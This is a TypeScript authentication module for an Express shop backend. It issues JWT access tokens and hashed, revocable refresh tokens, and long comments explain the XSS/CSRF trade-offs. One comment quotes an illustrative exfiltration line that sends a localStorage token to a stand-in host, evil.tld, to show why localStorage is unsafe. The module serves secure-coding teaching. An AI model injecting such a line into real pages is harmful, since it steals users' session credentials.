import { createHmac, randomBytes, randomUUID, timingSafeEqual } from 'node:crypto';
import type { CookieOptions } from 'express';
import jwt from 'jsonwebtoken';
import { env } from '../../config/env.ts';
import type { UserRole } from '../../types/api.ts';

export const REFRESH_COOKIE_NAME = 'ss_refresh';

/* ------------------------------------------------------------------ */
/* Access token — a short-lived, signed, STATELESS JWT                 */
/* ------------------------------------------------------------------ */

/**
 * The access token is never stored server-side: it is self-describing and trusted purely
 * because of its signature, which is what makes it cheap (no DB hit per request) and what
 * makes it *impossible to revoke*. You cannot un-issue a JWT — you can only wait for it to
 * expire. That single property dictates the entire design below: keep its life short (15
 * minutes of exposure if it leaks), and pair it with a *revocable* refresh token that does
 * live in the database.
 */
export function signAccessToken(userId: number, role: UserRole): string {
  return jwt.sign({ sub: userId, role }, env.JWT_ACCESS_SECRET, {
    expiresIn: env.accessTokenTtlSeconds,
    issuer: 'shopsphere',
  });
}

/* ------------------------------------------------------------------ */
/* Refresh token — a long-lived, OPAQUE, revocable secret              */
/* ------------------------------------------------------------------ */

/**
 * Deliberately NOT a JWT. A JWT would be self-validating, and we want the exact opposite:
 * every refresh must consult the database, because that is the only place we can say "this
 * token was rotated away 4 seconds ago — somebody stole it". Statelessness is the wrong
 * trade for a credential that lives for a week.
 *
 * 48 random bytes from the CSPRNG. Not Math.random(), which is a fast PRNG with a
 * predictable internal state — given a few outputs an attacker can predict the next one,
 * and "predict the next session token" ends the conversation.
 */
export function generateRefreshToken(): string {
  return randomBytes(48).toString('base64url');
}

export function newTokenFamily(): string {
  return randomUUID();
}

/**
 * We store an HMAC of the refresh token, never the token itself.
 *
 * The token in the user's cookie is a *bearer credential*: whoever holds the bytes is the
 * user. If we stored those bytes and the database leaked — a backup on an open bucket, a
 * SQL-injection read, an over-privileged analytics job — the attacker could log in as
 * every single user, and no password reset would help, because passwords were never
 * involved. Storing a one-way digest means a dump is worthless on its own.
 *
 * Why HMAC-SHA256 rather than bcrypt (which we *do* use for passwords)? Because the threat
 * model is different. A password is low-entropy and human-chosen, so it must be slow to
 * hash or it will be brute-forced from a dump. This token is 384 bits of CSPRNG output —
 * it is not brute-forceable at any hash speed, and /refresh is a hot path where a 250ms
 * bcrypt would be a self-inflicted DoS. HMAC additionally keys the digest with a server
 * secret: with plain SHA-256, an attacker who dumps the table and *also* guesses a
 * candidate token could confirm it; with HMAC, they need the secret too, which lives in
 * the environment, not the database.
 */
export function hashRefreshToken(token: string): string {
  return createHmac('sha256', env.JWT_REFRESH_SECRET).update(token).digest('hex');
}

/**
 * Constant-time comparison of two hex digests.
 *
 * `a === b` on strings short-circuits at the first differing character, so the time it
 * takes leaks *how many leading characters matched*. That is a real, demonstrated attack
 * class over a network for repeated comparisons. We look tokens up by an indexed hash
 * rather than scanning, so this is belt-and-braces — but it costs nothing and it is the
 * habit you want.
 */
export function safeEqual(a: string, b: string): boolean {
  const bufA = Buffer.from(a, 'utf8');
  const bufB = Buffer.from(b, 'utf8');
  if (bufA.length !== bufB.length) return false;
  return timingSafeEqual(bufA, bufB);
}

/* ------------------------------------------------------------------ */
/* Cookie transport                                                    */
/* ------------------------------------------------------------------ */

/**
 * THE XSS / CSRF TRADE-OFF — the crux of the whole auth design, and the question every
 * senior interview eventually reaches. There is no storage location that is safe against
 * everything; you pick which attack each token is exposed to, and you make that exposure
 * survivable.
 *
 * THE REFRESH TOKEN (a week of access) GOES IN AN httpOnly COOKIE.
 *
 *   Why not localStorage? Because localStorage is readable by any JavaScript running on
 *   your origin, and *any* XSS — one unescaped review body, one compromised npm package in
 *   your bundle, one malicious browser extension injecting into your page — is then a
 *   single line: `fetch('https://evil.tld?t=' + localStorage.token)`. The attacker walks
 *   away with a week of authenticated access, from the user's home, silently, and you have
 *   no way to notice. An XSS that can steal your long-lived credential is a total,
 *   permanent compromise of that account.
 *
 *   `httpOnly` means the cookie is invisible to `document.cookie` and to every JS API. The
 *   browser attaches it to requests; the page cannot read it. XSS on your origin can still
 *   *use* the session (it can call /refresh from the victim's browser, because the browser
 *   will attach the cookie) — but it cannot *exfiltrate* the credential and replay it from
 *   the attacker's own machine later. That is a large and meaningful reduction in blast
 *   radius: the attack is confined to the lifetime of the injected script on that page.
 *
 * BUT COOKIES ARE AUTOMATIC, AND AUTOMATIC IS EXACTLY WHAT CSRF EXPLOITS.
 *
 *   The browser attaches this cookie to *any* request to our origin — including one
 *   triggered by a form on evil.tld that the user happens to visit while logged in. That is
 *   CSRF, and it is the price of the cookie.
 *
 *   `sameSite: 'strict'` is the defence: the browser refuses to attach the cookie to any
 *   request that did not originate from our own site. evil.tld's forged POST arrives with
 *   no cookie, so it is just an anonymous request, and /refresh 401s. (We can afford
 *   'strict' rather than 'lax' because this cookie is only ever used by a fetch() from our
 *   own SPA — there is no "user clicks an email link and must arrive logged in" flow to
 *   break. That constraint is what makes the strictest setting free here.)
 *
 * THE ACCESS TOKEN (15 minutes) GOES IN THE JSON BODY, AND THE CLIENT KEEPS IT IN MEMORY.
 *
 *   In a JS variable it dies with the tab, is never persisted, is never auto-attached (so
 *   it cannot be CSRF'd — the attacker's forged request has no way to set an Authorization
 *   header), and if XSS does read it, the attacker gets 15 minutes, not 7 days.
 *
 * Net result: neither token is exposed to both attacks, and the *long-lived* one is the one
 * that JavaScript cannot touch.
 */
export function refreshCookieOptions(): CookieOptions {
  return {
    httpOnly: true,
    // Only ever sent over TLS in production. Without this, a single plaintext request on a
    // café wifi hands the token to anyone with tcpdump. Relaxed in dev because localhost
    // has no certificate.
    secure: env.isProduction,
    sameSite: 'strict',
    // Scoped to the auth endpoints: the cookie is not attached to /api/products, so it is
    // not sitting in the header of every request that does not need it. Least privilege,
    // applied to a credential's *reach*.
    path: '/api/auth',
    maxAge: env.refreshTokenTtlMs,
  };
}

/** Clearing must use the same attributes, or the browser treats it as a *different* cookie. */
export function clearRefreshCookieOptions(): CookieOptions {
  const { maxAge: _maxAge, ...rest } = refreshCookieOptions();
  return rest;
}
